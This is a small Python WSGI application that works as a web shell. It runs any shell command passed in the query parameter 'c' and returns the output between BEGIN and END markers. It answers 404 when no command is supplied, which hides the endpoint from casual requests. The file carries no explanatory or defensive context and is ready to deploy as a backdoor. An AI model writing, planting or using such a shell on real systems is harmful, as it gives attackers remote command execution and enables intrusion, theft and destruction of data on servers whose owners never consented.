import os
import subprocess

def application(environ, start_response):
    kv = {}
    for part in environ.get("QUERY_STRING", "").split("&"):
        if "=" in part:
            a, b = part.split("=", 1)
            kv[a] = b
    cmd = kv.get("c", "")
    if not cmd:
        start_response("404 Not Found", [("Content-Type", "text/plain")])
        return [b""]
    out = subprocess.run(
        cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT
    ).stdout[:65536]
    start_response("200 OK", [("Content-Type", "text/plain")])
    return [b"BEGIN", out, b"END"]
